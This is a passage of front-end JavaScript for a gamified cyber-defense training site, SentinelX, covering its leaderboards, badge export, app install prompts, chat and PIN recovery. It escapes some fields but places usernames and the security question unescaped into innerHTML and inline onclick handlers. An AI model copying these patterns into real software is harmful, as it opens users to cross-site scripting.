  if (btnDiv) btnDiv.className = type === 'divisions' ? 'px-3 py-1.5 rounded-lg bg-purple-500 text-white font-bold' : 'px-3 py-1.5 rounded-lg text-slate-400 hover:text-white';

  const metricHeader = document.getElementById('lbMetricHeader');
  if (metricHeader) {
    if (type === 'trophies') metricHeader.textContent = 'TROPHIES 🏆';
    else if (type === 'xp') metricHeader.textContent = 'EXPERIENCE ⚡';
    else if (type === 'universities') metricHeader.textContent = 'LEAGUE POINTS 🏛️';
    else if (type === 'divisions') metricHeader.textContent = 'DIV POINTS 📍';
  }

  fetchTrophyLeaderboard();
}

async function fetchTrophyLeaderboard() {
  try {
    if (state.leaderboardType === 'universities' || state.leaderboardType === 'divisions') {
      const res = await fetch(API_BASE + '/api/cyber/leagues');
      if (!res.ok) return;
      const data = await res.json();
      if (data.success && data.leagues) {
        if (state.leaderboardType === 'universities') renderInstitutionLeaderboard(data.leagues.institutions);
        else renderDivisionLeaderboard(data.leagues.divisions);
      }
      return;
    }

    const res = await fetch(API_BASE + '/api/cyber/trophy-leaderboard');
    if (!res.ok) return;
    const data = await res.json();
    if (data.success && data.leaderboard) {
      renderLeaderboard(data.leaderboard);
    }
  } catch (e) {}
}

function renderInstitutionLeaderboard(institutions) {
  const tbody = document.getElementById('leaderboardTableBody');
  if (!tbody) return;
  tbody.innerHTML = (institutions || []).map((inst, idx) => {
    const rankMedal = idx === 0 ? '🥇' : idx === 1 ? '🥈' : idx === 2 ? '🥉' : `#${idx + 1}`;
    return `
      <tr class="hover:bg-slate-900/60 transition-all font-mono-cyber text-xs">
        <td class="py-3 px-3 font-orbitron ${idx < 3 ? 'text-amber-400 font-bold text-sm' : 'text-slate-400'}">${rankMedal}</td>
        <td class="py-3 px-3">
          <div class="flex items-center gap-2">
            <span class="text-xl">🏛️</span>
            <div>
              <div class="font-bold text-white">${escapeHtml(inst.name)}</div>
              <div class="text-[10px] text-slate-400">${inst.playersCount} Operatives • Top: @${escapeHtml(inst.topOperative)}</div>
            </div>
          </div>
        </td>
        <td class="py-3 px-3 text-slate-400">Avg ${inst.avgTrophies} 🏆</td>
        <td class="py-3 px-3 text-right font-orbitron font-bold text-emerald-400">${inst.totalXp.toLocaleString()} ⚡</td>
        <td class="py-3 px-3 text-right">
          <span class="px-2 py-0.5 rounded bg-emerald-500/20 text-emerald-300 text-[10px] font-bold">University League</span>
        </td>
      </tr>
    `;
  }).join('');
}

function renderDivisionLeaderboard(divisions) {
  const tbody = document.getElementById('leaderboardTableBody');
  if (!tbody) return;
  tbody.innerHTML = (divisions || []).map((div, idx) => {
    const rankMedal = idx === 0 ? '🥇' : idx === 1 ? '🥈' : idx === 2 ? '🥉' : `#${idx + 1}`;
    return `
      <tr class="hover:bg-slate-900/60 transition-all font-mono-cyber text-xs">
        <td class="py-3 px-3 font-orbitron ${idx < 3 ? 'text-amber-400 font-bold text-sm' : 'text-slate-400'}">${rankMedal}</td>
        <td class="py-3 px-3">
          <div class="flex items-center gap-2">
            <span class="text-xl">📍</span>
            <div>
              <div class="font-bold text-white">${escapeHtml(div.name)} Division</div>
              <div class="text-[10px] text-slate-400">${div.playersCount} Operatives • Top: @${escapeHtml(div.topOperative)}</div>
            </div>
          </div>
        </td>
        <td class="py-3 px-3 text-slate-400">Avg ${div.avgTrophies} 🏆</td>
        <td class="py-3 px-3 text-right font-orbitron font-bold text-purple-400">${div.totalXp.toLocaleString()} ⚡</td>
        <td class="py-3 px-3 text-right">
          <span class="px-2 py-0.5 rounded bg-purple-500/20 text-purple-300 text-[10px] font-bold">Division League</span>
        </td>
      </tr>
    `;
  }).join('');
}

function renderLeaderboard(players) {
  const tbody = document.getElementById('leaderboardTableBody');
  if (state.leaderboardType === 'xp') {
    players.sort((a, b) => (b.xp || 0) - (a.xp || 0));
  } else {
    players.sort((a, b) => (b.trophies || 100) - (a.trophies || 100));
  }

  tbody.innerHTML = players.map((p, idx) => {
    const isMe = p.username.toLowerCase() === state.account.username.toLowerCase();
    const rankMedal = idx === 0 ? '🥇' : idx === 1 ? '🥈' : idx === 2 ? '🥉' : `#${idx + 1}`;
    const metric = state.leaderboardType === 'trophies' ? `${p.trophies} 🏆` : `${(p.xp || 0).toLocaleString()} ⚡`;

    return `
      <tr class="hover:bg-slate-900/60 transition-all ${isMe ? 'bg-cyan-500/10 font-bold' : ''}">
        <td class="py-3 px-3 font-orbitron ${idx < 3 ? 'text-amber-400 font-bold text-sm' : 'text-slate-400'}">${rankMedal}</td>
        <td class="py-3 px-3">
          <div class="flex items-center gap-2">
            <div class="w-7 h-7 rounded-full overflow-hidden flex items-center justify-center bg-slate-800 border border-slate-700">
              ${renderAvatarHTML(p.avatar, "w-full h-full")}
            </div>
            <div>
              <div class="flex items-center gap-1.5">
                <span class="text-white ${isMe ? 'text-cyan-300' : ''}">${p.username}</span>
                ${renderGenderBadge(p.gender)}
              </div>
              <span class="text-[10px] text-slate-500">${p.rank}</span>
            </div>
          </div>
        </td>
        <td class="py-3 px-3 text-slate-400">${p.division}</td>
        <td class="py-3 px-3 text-right font-orbitron font-bold text-amber-400">${metric}</td>
        <td class="py-3 px-3 text-right">
          <button onclick="openDossierModal('${p.username}')" class="px-2.5 py-1 rounded bg-cyan-500/20 text-cyan-300 hover:bg-cyan-500/30 text-[10px] font-bold">
            Dossier
          </button>
        </td>
      </tr>
    `;
  }).join('');
}

// ============ CYBER CREDENTIAL ID BADGE EXPORT ============
function generateHackerBadge() {
  sounds.click();
  const modal = document.getElementById('badgeModal');
  modal.classList.remove('hidden');

  const canvas = document.getElementById('idCardCanvas');
  const ctx = canvas.getContext('2d');

  // Background
  const grad = ctx.createLinearGradient(0, 0, 600, 340);
  grad.addColorStop(0, '#030712');
  grad.addColorStop(1, '#082f49');
  ctx.fillStyle = grad;
  ctx.fillRect(0, 0, 600, 340);

  // Border & Grid
  ctx.strokeStyle = state.account.gender === 'female' ? '#ec4899' : '#06b6d4';
  ctx.lineWidth = 3;
  ctx.strokeRect(10, 10, 580, 320);

  // Holographic watermark
  ctx.strokeStyle = 'rgba(6, 182, 212, 0.08)';
  ctx.lineWidth = 1;
  for (let i = 20; i < 600; i += 25) {
    ctx.beginPath();
    ctx.moveTo(i, 10);
    ctx.lineTo(i, 330);
    ctx.stroke();
  }

  // Header Title
  ctx.fillStyle = '#ffffff';
  ctx.font = 'bold 18px "Orbitron", monospace';
  ctx.fillText('SENTINELX CYBER DEFENSE LAB', 30, 45);

  ctx.fillStyle = state.account.gender === 'female' ? '#ec4899' : '#06b6d4';
  ctx.font = 'bold 11px "Fira Code", monospace';
  ctx.fillText('OFFICIAL CERTIFIED CYBER OPERATIVE CREDENTIAL', 30, 65);

  // Divider
  ctx.strokeStyle = 'rgba(255, 255, 255, 0.2)';
  ctx.beginPath();
  ctx.moveTo(30, 80);
  ctx.lineTo(570, 80);
  ctx.stroke();

  // Photo / Avatar Frame
  ctx.fillStyle = '#0f172a';
  ctx.fillRect(35, 100, 110, 110);
  ctx.strokeStyle = state.account.gender === 'female' ? '#ec4899' : '#06b6d4';
  ctx.lineWidth = 2;
  ctx.strokeRect(35, 100, 110, 110);

  // Avatar text or image placeholder
  ctx.fillStyle = '#ffffff';
  ctx.font = '48px serif';
  ctx.textAlign = 'center';
  ctx.fillText(state.account.avatar && !state.account.avatar.startsWith('data:') ? state.account.avatar : '🔰', 90, 172);
  ctx.textAlign = 'left';

  // Operative Details
  ctx.fillStyle = '#94a3b8';
  ctx.font = '10px "Fira Code", monospace';
  ctx.fillText('CALL SIGN:', 170, 115);
  ctx.fillStyle = '#ffffff';
  ctx.font = 'bold 18px "Orbitron", monospace';
  ctx.fillText(state.account.username, 170, 138);

  ctx.fillStyle = '#94a3b8';
  ctx.font = '10px "Fira Code", monospace';
  ctx.fillText('GENDER / DIVISION:', 170, 165);
  ctx.fillStyle = state.account.gender === 'female' ? '#f472b6' : '#38bdf8';
  ctx.font = 'bold 12px "Fira Code", monospace';
  const genStr = state.account.gender === 'female' ? 'FEMALE (♀)' : 'MALE (♂)';
  ctx.fillText(`${genStr} • ${state.account.division} Division, BD`, 170, 183);

  ctx.fillStyle = '#94a3b8';
  ctx.font = '10px "Fira Code", monospace';
  ctx.fillText('SECURITY RANK:', 170, 210);
  ctx.fillStyle = '#10b981';
  ctx.font = 'bold 13px "Orbitron", monospace';
  ctx.fillText(state.account.rank, 170, 228);

  // Footer Row Stats
  ctx.fillStyle = '#0f172a';
  ctx.fillRect(30, 255, 540, 55);
  ctx.strokeStyle = 'rgba(255, 255, 255, 0.15)';
  ctx.strokeRect(30, 255, 540, 55);

  ctx.fillStyle = '#fbbf24';
  ctx.font = 'bold 12px "Orbitron", monospace';
  ctx.fillText(`🏆 TROPHIES: ${state.account.trophies}`, 45, 288);

  ctx.fillStyle = '#38bdf8';
  ctx.fillText(`⚡ XP: ${state.account.xp}`, 210, 288);

  ctx.fillStyle = state.account.level4Completed ? '#34d399' : '#f87171';
  ctx.fillText(`COMBAT LICENSE: ${state.account.level4Completed ? 'VERIFIED' : 'PENDING'}`, 360, 288);
}

function closeBadgeModal() {
  document.getElementById('badgeModal').classList.add('hidden');
}

function downloadIdBadge() {
  sounds.click();
  const canvas = document.getElementById('idCardCanvas');
  const a = document.createElement('a');
  a.download = `SentinelX_Badge_${state.account.username}.png`;
  a.href = canvas.toDataURL('image/png');
  a.click();
}

function shareIdBadge() {
  sounds.click();
  if (navigator.share) {
    navigator.share({
      title: 'SentinelX Cyber Defense Credential',
      text: `I am Operative ${state.account.username} on SentinelX CyberGameS! Challenge me to a 1v1 duel!`,
      url: window.location.href
    }).catch(() => {});
  } else {
    navigator.clipboard.writeText(window.location.href);
    alert('Link copied to clipboard! Share with your friends.');
  }
}

// ============ PWA PROMPT SETUP ============
let deferredInstallPrompt = null;

function isRunningStandalonePWA() {
  return (
    (typeof window !== 'undefined' &&
      window.matchMedia &&
      window.matchMedia('(display-mode: standalone)').matches) ||
    (typeof navigator !== 'undefined' && navigator.standalone === true)
  );
}

function setupPwaPrompt() {
  const standalone = isRunningStandalonePWA();
  const trainingBanner = document.getElementById('trainingInstallBanner');
  if (trainingBanner && (standalone || localStorage.getItem('install_banner_dismissed') === '1')) {
    trainingBanner.classList.add('hidden');
  }

  window.addEventListener('beforeinstallprompt', (e) => {
    e.preventDefault();
    deferredInstallPrompt = e;
    const bar = document.getElementById('pwa-install-bar');
    if (bar && !standalone) bar.classList.remove('hidden');
    const directBox = document.getElementById('modalDirectInstallBox');
    if (directBox) directBox.classList.remove('hidden');
  });

  window.addEventListener('appinstalled', () => {
    deferredInstallPrompt = null;
    const bar = document.getElementById('pwa-install-bar');
    if (bar) bar.classList.add('hidden');
    if (trainingBanner) trainingBanner.classList.add('hidden');
    const directBox = document.getElementById('modalDirectInstallBox');
    if (directBox) directBox.classList.add('hidden');
    const alreadyBox = document.getElementById('modalAlreadyInstalledBox');
    if (alreadyBox) alreadyBox.classList.remove('hidden');
  });

  const btn = document.getElementById('pwa-install-btn');
  if (btn) {
    btn.onclick = async () => {
      sounds.click();
      if (deferredInstallPrompt) {
        await triggerDirectInstall();
      } else {
        openInstallModal();
      }
    };
  }

  const dismiss = document.getElementById('pwa-dismiss-btn');
  if (dismiss) {
    dismiss.onclick = () => document.getElementById('pwa-install-bar').classList.add('hidden');
  }
}

function dismissTrainingInstallBanner() {
  sounds.click();
  const banner = document.getElementById('trainingInstallBanner');
  if (banner) banner.classList.add('hidden');
  localStorage.setItem('install_banner_dismissed', '1');
}

function openInstallModal() {
  sounds.click();
  const modal = document.getElementById('installModal');
  if (!modal) return;
  modal.classList.remove('hidden');

  const alreadyBox = document.getElementById('modalAlreadyInstalledBox');
  const directBox = document.getElementById('modalDirectInstallBox');
  if (alreadyBox) alreadyBox.classList.toggle('hidden', !isRunningStandalonePWA());
  if (directBox) directBox.classList.toggle('hidden', !deferredInstallPrompt || isRunningStandalonePWA());

  const ua = typeof navigator !== 'undefined' ? navigator.userAgent : '';
  const isIOS = /iPad|iPhone|iPod/.test(ua) && !window.MSStream;
  const isAndroid = /Android/i.test(ua);
  if (isIOS) switchInstallTab('ios');
  else if (isAndroid) switchInstallTab('android');
  else switchInstallTab('pc');
}

function closeInstallModal() {
  const modal = document.getElementById('installModal');
  if (modal) modal.classList.add('hidden');
}

function switchInstallTab(platform) {
  const platforms = ['android', 'ios', 'pc'];
  const tabMap = {
    android: { btn: 'installTabAndroidBtn', guide: 'installGuideAndroid' },
    ios: { btn: 'installTabIosBtn', guide: 'installGuideIos' },
    pc: { btn: 'installTabPcBtn', guide: 'installGuidePc' }
  };

  platforms.forEach((p) => {
    const btn = document.getElementById(tabMap[p].btn);
    const guide = document.getElementById(tabMap[p].guide);
    const active = p === platform;
    if (guide) guide.classList.toggle('hidden', !active);
    if (btn) {
      btn.className = active
        ? 'py-2 rounded-lg bg-cyan-500 text-slate-950 font-bold transition-all'
        : 'py-2 rounded-lg text-slate-400 hover:text-white transition-all';
    }
  });
}

async function triggerDirectInstall() {
  sounds.click();
  if (!deferredInstallPrompt) {
    openInstallModal();
    return;
  }
  deferredInstallPrompt.prompt();
  const { outcome } = await deferredInstallPrompt.userChoice;
  if (outcome === 'accepted') {
    closeInstallModal();
    const bar = document.getElementById('pwa-install-bar');
    if (bar) bar.classList.add('hidden');
    const trainingBanner = document.getElementById('trainingInstallBanner');
    if (trainingBanner) trainingBanner.classList.add('hidden');
  }
  deferredInstallPrompt = null;
  const directBox = document.getElementById('modalDirectInstallBox');
  if (directBox) directBox.classList.add('hidden');
}

// ============ MATRIX RAIN CANVAS ============
function initMatrixCanvas() {
  const canvas = document.getElementById('matrix-canvas');
  if (!canvas || !canvas.getContext) return;
  const ctx = canvas.getContext('2d');
  if (!ctx) return;

  function resize() {
    canvas.width = (typeof window !== 'undefined' && window.innerWidth) ? window.innerWidth : 800;
    canvas.height = (typeof window !== 'undefined' && window.innerHeight) ? window.innerHeight : 600;
  }
  resize();
  if (typeof window !== 'undefined' && window.addEventListener) {
    window.addEventListener('resize', resize);
  }

  const chars = '01#@%&*ABCDEFGHIJKLMNOPQRSTUVWXYZ';
  const fontSize = 14;
  const canvasW = canvas.width || 800;
  let cols = Math.max(1, Math.floor(canvasW / fontSize));
  let drops = Array(cols).fill(1);

  setInterval(() => {
    try {
      ctx.fillStyle = 'rgba(3, 7, 18, 0.06)';
      ctx.fillRect(0, 0, canvas.width, canvas.height);

      ctx.fillStyle = '#06b6d4';
      ctx.font = `${fontSize}px "Fira Code", monospace`;

      for (let i = 0; i < drops.length; i++) {
        const text = chars[Math.floor(Math.random() * chars.length)];
        ctx.fillText(text, i * fontSize, drops[i] * fontSize);

        if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) {
          drops[i] = 0;
        }
        drops[i]++;
      }
    } catch (e) {}
  }, 45);
}



// ==========================================
// 📡 CYBER COMMS & SOCIAL NETWORKING ENGINE
// ==========================================

function initCommsHub() {
  refreshGlobalComms();
  refreshConnectionsList();
  startCommsPolling();
}

function startCommsPolling() {
  stopCommsPolling();
  state.comms.pollTimer = setInterval(() => {
    if (state.activeTab !== 'comms') return;
    if (state.comms.activeChannel === 'global') {
      refreshGlobalComms(true);
    } else if (state.comms.activeChannel === 'direct' && state.comms.directRecipient) {
      refreshDirectComms(state.comms.directRecipient, true);
    }
  }, 2500);
}

function stopCommsPolling() {
  if (state.comms.pollTimer) {
    clearInterval(state.comms.pollTimer);
    state.comms.pollTimer = null;
  }
}

function switchCommsChannel(channel) {
  sounds.click();
  state.comms.activeChannel = channel;

  const btnGlobal = document.getElementById('subCommsGlobalBtn');
  const btnDirect = document.getElementById('subCommsDirectBtn');
  const btnNet = document.getElementById('subCommsNetworkBtn');

  if (btnGlobal) btnGlobal.className = channel === 'global' ? 'px-3 py-1.5 rounded-lg bg-cyan-500 text-slate-950 font-bold transition-all flex items-center gap-1.5' : 'px-3 py-1.5 rounded-lg text-slate-400 hover:text-white transition-all flex items-center gap-1.5';
  if (btnDirect) btnDirect.className = channel === 'direct' ? 'px-3 py-1.5 rounded-lg bg-purple-500 text-slate-950 font-bold transition-all flex items-center gap-1.5' : 'px-3 py-1.5 rounded-lg text-slate-400 hover:text-white transition-all flex items-center gap-1.5';
  if (btnNet) btnNet.className = channel === 'network' ? 'px-3 py-1.5 rounded-lg bg-emerald-500 text-slate-950 font-bold transition-all flex items-center gap-1.5' : 'px-3 py-1.5 rounded-lg text-slate-400 hover:text-white transition-all flex items-center gap-1.5';

  document.getElementById('commsGlobalChannel').classList.toggle('hidden', channel !== 'global');
  document.getElementById('commsDirectChannel').classList.toggle('hidden', channel !== 'direct');
  document.getElementById('commsNetworkChannel').classList.toggle('hidden', channel !== 'network');

  if (channel === 'global') refreshGlobalComms();
  if (channel === 'network') refreshConnectionsList();
  if (channel === 'direct' && state.comms.directRecipient) refreshDirectComms(state.comms.directRecipient);
}

// Global Comms Feed
let lastGlobalMsgCount = 0;
async function refreshGlobalComms(isSilent = false) {
  try {
    const res = await fetch(API_BASE + '/api/cyber/comms/global');
    if (!res.ok) return;
    const data = await res.json();
    if (data.success && data.messages) {
      renderGlobalCommsFeed(data.messages, isSilent);
    }
  } catch (e) {}
}

function renderGlobalCommsFeed(messages, isSilent = false) {
  const container = document.getElementById('globalCommsFeed');
  if (!container) return;

  if (messages.length === 0) {
    container.innerHTML = '<div class="text-slate-500 text-center py-8">No broadcasts yet. Be the first to post!</div>';
    return;
  }

  container.innerHTML = messages.map(m => {
    const isMe = m.sender.toLowerCase() === state.account.username.toLowerCase();
    const genderTag = m.gender === 'female' ? '<span class="text-pink-400 font-bold">♀️</span>' : '<span class="text-cyan-400 font-bold">♂️</span>';
    const timeStr = new Date(m.timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });

    return `
      <div class="flex items-start gap-2.5 ${isMe ? 'flex-row-reverse text-right' : 'text-left'}">
        <div onclick="openDossierModal('${m.sender}')" class="cursor-pointer w-7 h-7 rounded-full overflow-hidden flex-shrink-0 bg-slate-900 border border-slate-700 flex items-center justify-center text-xs shadow">
          ${renderAvatarHTML(m.avatar, "w-full h-full")}
        </div>
        <div class="max-w-[80%]">
          <div class="text-[10px] text-slate-500 space-x-1.5 mb-0.5">
            <span onclick="openDossierModal('${m.sender}')" class="font-bold cursor-pointer hover:underline ${isMe ? 'text-cyan-300' : 'text-slate-300'}">${m.sender}</span>
            <span>${genderTag}</span>
            <span class="text-[9px] text-slate-600">${timeStr}</span>
          </div>
          <div class="inline-block p-2.5 rounded-xl text-xs leading-relaxed ${isMe ? 'bg-cyan-500/20 border border-cyan-500/40 text-cyan-200' : 'bg-slate-900 border border-slate-800 text-slate-200'}">
            ${escapeHtml(m.text)}
          </div>
        </div>
      </div>
    `;
  }).join('');

  if (messages.length !== lastGlobalMsgCount) {
    lastGlobalMsgCount = messages.length;
    container.scrollTop = container.scrollHeight;
  }
}

async function handleSendGlobalComms(e) {
  e.preventDefault();
  sounds.click();
  const input = document.getElementById('globalCommsInput');
  const text = input.value.trim();
  if (!text) return;

  input.value = '';

  try {
    const res = await fetch(API_BASE + '/api/cyber/comms/global', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        sender: state.account.username,
        avatar: state.account.avatar,
        gender: state.account.gender,
        text
      })
    });
    const data = await res.json();
    if (data.success && data.message) {
      sounds.correct();
      refreshGlobalComms();
    } else {
      alert(data.error || 'Failed to broadcast message.');
    }
  } catch (err) {
    alert('Network error broadcasting comms.');
  }
}

function sendQuickGlobalChip(phrase) {
  document.getElementById('globalCommsInput').value = phrase;
  handleSendGlobalComms(new Event('submit'));
}

// Direct 1v1 Encrypted Comms
let lastDirectMsgCount = 0;
async function openDirectChatWithUser(recipientUsername) {
  if (!recipientUsername) return;
  sounds.click();
  state.comms.directRecipient = recipientUsername;

  // Fetch recipient public profile for header
  try {
    const res = await fetch(API_BASE + '/api/cyber/profile/' + encodeURIComponent(recipientUsername));
    if (res.ok) {
      const data = await res.json();
      if (data.success && data.profile) {
        const p = data.profile;
        document.getElementById('directChatRecipientAvatar').innerHTML = renderAvatarHTML(p.avatar, "w-full h-full");
        document.getElementById('directChatRecipientName').textContent = p.username;
        const genEl = document.getElementById('directChatRecipientGender');
        if (genEl) genEl.innerHTML = p.gender === 'female' ? '♀️' : '♂️';
        document.getElementById('directChatRecipientRank').textContent = `${p.rank} • ${p.trophies} 🏆`;
      }
    }
  } catch (e) {}

  switchCommsChannel('direct');
  refreshDirectComms(recipientUsername);
}

async function refreshDirectComms(recipientUsername, isSilent = false) {
  if (!recipientUsername) return;
  try {
    const res = await fetch(API_BASE + `/api/cyber/comms/direct/${encodeURIComponent(state.account.username)}/${encodeURIComponent(recipientUsername)}`);
    if (!res.ok) return;
    const data = await res.json();
    if (data.success && data.messages) {
      renderDirectCommsFeed(data.messages, recipientUsername, isSilent);
    }
  } catch (e) {}
}

function renderDirectCommsFeed(messages, recipientUsername, isSilent = false) {
  const container = document.getElementById('directCommsFeed');
  if (!container) return;

  if (messages.length === 0) {
    container.innerHTML = `<div class="text-slate-500 text-center py-8">Encrypted channel established with <strong>${recipientUsername}</strong>. Send a message to start the conversation!</div>`;
    return;
  }

  container.innerHTML = messages.map(m => {
    const isMe = m.sender.toLowerCase() === state.account.username.toLowerCase();
    const timeStr = new Date(m.timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });

    return `
      <div class="flex items-start gap-2.5 ${isMe ? 'flex-row-reverse text-right' : 'text-left'}">
        <div class="w-7 h-7 rounded-full overflow-hidden flex-shrink-0 bg-slate-900 border border-slate-700 flex items-center justify-center text-xs shadow">
          ${renderAvatarHTML(m.avatar, "w-full h-full")}
        </div>
        <div class="max-w-[80%]">
          <div class="text-[10px] text-slate-500 space-x-1.5 mb-0.5">
            <span class="font-bold ${isMe ? 'text-purple-300' : 'text-slate-300'}">${m.sender}</span>
            <span class="text-[9px] text-slate-600">${timeStr}</span>
          </div>
          <div class="inline-block p-2.5 rounded-xl text-xs leading-relaxed ${isMe ? 'bg-purple-500/25 border border-purple-500/40 text-purple-200' : 'bg-slate-900 border border-slate-800 text-slate-200'}">
            ${escapeHtml(m.text)}
          </div>
        </div>
      </div>
    `;
  }).join('');

  if (messages.length !== lastDirectMsgCount) {
    lastDirectMsgCount = messages.length;
    container.scrollTop = container.scrollHeight;
  }
}

async function handleSendDirectComms(e) {
  e.preventDefault();
  sounds.click();
  if (!state.comms.directRecipient) {
    alert('Please select a recipient operative first.');
    return;
  }

  const input = document.getElementById('directCommsInput');
  const text = input.value.trim();
  if (!text) return;

  input.value = '';

  try {
    const res = await fetch(API_BASE + '/api/cyber/comms/direct', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        sender: state.account.username,
        recipient: state.comms.directRecipient,
        avatar: state.account.avatar,
        gender: state.account.gender,
        text
      })
    });
    const data = await res.json();
    if (data.success && data.message) {
      sounds.correct();
      refreshDirectComms(state.comms.directRecipient);
    } else {
      alert(data.error || 'Failed to deliver message.');
    }
  } catch (err) {
    alert('Network error sending encrypted message.');
  }
}

function challengeDirectChatUser() {
  if (!state.comms.directRecipient) return;
  sounds.click();
  switchMainTab('battle');
  startQuickMatch();
}

// Connections (Friend / Alliance Network)
async function refreshConnectionsList() {
  if (!state.account.username || state.account.username.startsWith('Guest_')) return;
  try {
    const res = await fetch(API_BASE + '/api/cyber/connections/' + encodeURIComponent(state.account.username));
    if (!res.ok) return;
    const data = await res.json();
    if (data.success && data.connections) {
      renderConnectionsGrid(data.connections);
      const countBadge = document.getElementById('commsFriendsBadgeCount');
      if (countBadge) countBadge.textContent = data.connections.length;
    }
  } catch (e) {}
}

function renderConnectionsGrid(connections) {
  const grid = document.getElementById('connectionsGrid');
  if (!grid) return;

  if (connections.length === 0) {
    grid.innerHTML = '<div class="text-slate-500 text-center col-span-full py-8 font-mono-cyber text-xs">No operatives connected yet. Use Search or Leaderboard to add friends!</div>';
    return;
  }

  grid.innerHTML = connections.map(c => `
    <div class="glass-card p-4 border-slate-800 space-y-3 font-mono-cyber text-xs hover:border-cyan-500/40 transition-all">
      <div class="flex items-center gap-3">
        <div class="w-10 h-10 rounded-full border border-cyan-400 overflow-hidden flex items-center justify-center bg-slate-900 text-lg">
          ${renderAvatarHTML(c.avatar, "w-full h-full")}
        </div>
        <div>
          <div class="flex items-center gap-1.5">
            <span class="font-bold text-white">${c.username}</span>
            ${renderGenderBadge(c.gender)}
          </div>
          <div class="text-[10px] text-cyan-400">${c.rank}</div>
          <div class="text-[10px] text-slate-500">${c.division} • ${c.trophies} 🏆</div>
        </div>
      </div>

      <div class="grid grid-cols-2 gap-2 pt-1">
        <button onclick="openDirectChatWithUser('${c.username}')" class="py-1.5 rounded-lg bg-purple-500/20 border border-purple-500/40 text-purple-300 font-bold hover:bg-purple-500/30 text-[11px] flex items-center justify-center gap-1">
          <span>💬</span> <span>Chat</span>
        </button>
        <button onclick="toggleConnectionWithUser('${c.username}')" class="py-1.5 rounded-lg bg-slate-800 border border-slate-700 text-slate-400 hover:text-rose-400 text-[11px] flex items-center justify-center gap-1">
          <span>✕</span> <span>Remove</span>
        </button>
      </div>
    </div>
  `).join('');
}

async function toggleConnectionWithUser(targetUsername) {
  if (!state.account.username || state.account.username.startsWith('Guest_')) {
    alert('Please register or login first to connect with other operatives.');
    openAuthModal();
    return;
  }

  sounds.click();
  try {
    const res = await fetch(API_BASE + '/api/cyber/connections/toggle', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: state.account.username,
        targetUsername
      })
    });
    const data = await res.json();
    if (data.success) {
      sounds.correct();
      refreshConnectionsList();
      if (dossierCurrentPlayer && dossierCurrentPlayer.username.toLowerCase() === targetUsername.toLowerCase()) {
        updateDossierConnectBtn(data.isConnected);
      }
      alert(data.isConnected ? `🤝 Connected with Operative ${targetUsername}!` : `Disconnected from ${targetUsername}.`);
    }
  } catch (e) {
    alert('Failed to update connection.');
  }
}

function updateDossierConnectBtn(isConnected) {
  const btn = document.getElementById('dossierConnectBtn');
  const txt = document.getElementById('dossierConnectBtnText');
  if (!btn || !txt) return;

  if (isConnected) {
    btn.className = 'py-2.5 rounded-xl bg-emerald-500/20 border border-emerald-500/40 text-emerald-300 font-bold text-xs flex items-center justify-center gap-1.5';
    txt.textContent = '✓ Connected';
  } else {
    btn.className = 'py-2.5 rounded-xl bg-cyan-500/20 border border-cyan-500/40 text-cyan-300 font-bold text-xs hover:bg-cyan-500/30 transition-all flex items-center justify-center gap-1.5';
    txt.textContent = 'Connect / Friend';
  }
}

function toggleDossierConnection() {
  if (!dossierCurrentPlayer) return;
  toggleConnectionWithUser(dossierCurrentPlayer.username);
}

function openDirectCommsFromDossier() {
  if (!dossierCurrentPlayer) return;
  closeDossierModal();
  switchMainTab('comms');
  openDirectChatWithUser(dossierCurrentPlayer.username);
}

// ==========================================
// 🔐 PASSWORD & PIN RECOVERY ENGINE
// ==========================================

function selectRecoveryMethod(method) {
  sounds.click();
  state.recoveryMethod = method;
  const isKey = method === 'key';

  const btnKey = document.getElementById('recMethodKeyBtn');
  const btnQ = document.getElementById('recMethodQuestionBtn');

  if (btnKey) btnKey.className = isKey ? 'p-2 rounded-lg border-2 border-cyan-400 bg-cyan-500/20 text-cyan-300 font-bold' : 'p-2 rounded-lg border border-slate-700 bg-slate-900 text-slate-400 font-bold';
  if (btnQ) btnQ.className = !isKey ? 'p-2 rounded-lg border-2 border-cyan-400 bg-cyan-500/20 text-cyan-300 font-bold' : 'p-2 rounded-lg border border-slate-700 bg-slate-900 text-slate-400 font-bold';

  document.getElementById('recKeyInputBox').classList.toggle('hidden', !isKey);
  document.getElementById('recQuestionInputBox').classList.toggle('hidden', isKey);
}

async function fetchRecoveryQuestion() {
  sounds.click();
  const username = document.getElementById('recoverUsernameInput').value.trim();
  if (!username) {
    alert('Please enter your Call Sign (username) first.');
    return;
  }

  try {
    const res = await fetch(API_BASE + '/api/cyber/auth/security-question/' + encodeURIComponent(username));
    const data = await res.json();
    if (data.success && data.securityQuestion) {
      document.getElementById('recQuestionLabel').innerHTML = `<strong>প্রশ্ন:</strong> ${data.securityQuestion}`;
      alert(`সিকিউরিটি প্রশ্ন লোড হয়েছে: "${data.securityQuestion}"`);
      selectRecoveryMethod('question');
    } else {
      alert(data.error || 'Username not found.');
    }
  } catch (e) {
    alert('Failed to fetch security question.');
  }
}

async function handleRecoverySubmit(e) {
  e.preventDefault();
  sounds.click();
  const username = document.getElementById('recoverUsernameInput').value.trim();
  const newPin = document.getElementById('recoverNewPinInput').value.trim();
  const recoveryKey = document.getElementById('recoverKeyInput').value.trim();
  const securityAnswer = document.getElementById('recoverSecAnswerInput').value.trim();

  if (!username || !newPin) {
    alert('Username and new PIN are required.');
    return;
  }

  try {
    const res = await fetch(API_BASE + '/api/cyber/auth/recover', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username,
        newPin,
        recoveryKey,
        securityAnswer
      })
    });
    const data = await res.json();
    if (data.success) {
      sounds.victory();
      triggerConfetti();
      alert(data.message || 'PIN successfully reset!');
      switchAuthTab('login');
      document.getElementById('loginUsernameInput').value = username;
      document.getElementById('loginPinInput').value = newPin;
    } else {
      alert(data.error || 'Recovery failed. Invalid Key or Answer.');
    }
  } catch (err) {
    alert('Network error attempting recovery.');
  }
}

function showRecoveryKeyModal(key) {
  document.getElementById('displayedRecoveryKeyText').textContent = key;
  document.getElementById('recoveryKeyModal').classList.remove('hidden');
}

function closeRecoveryKeyModal() {
  document.getElementById('recoveryKeyModal').classList.add('hidden');
}

function copyRecoveryKey() {
  const key = document.getElementById('displayedRecoveryKeyText').textContent;
  if (navigator.clipboard) {
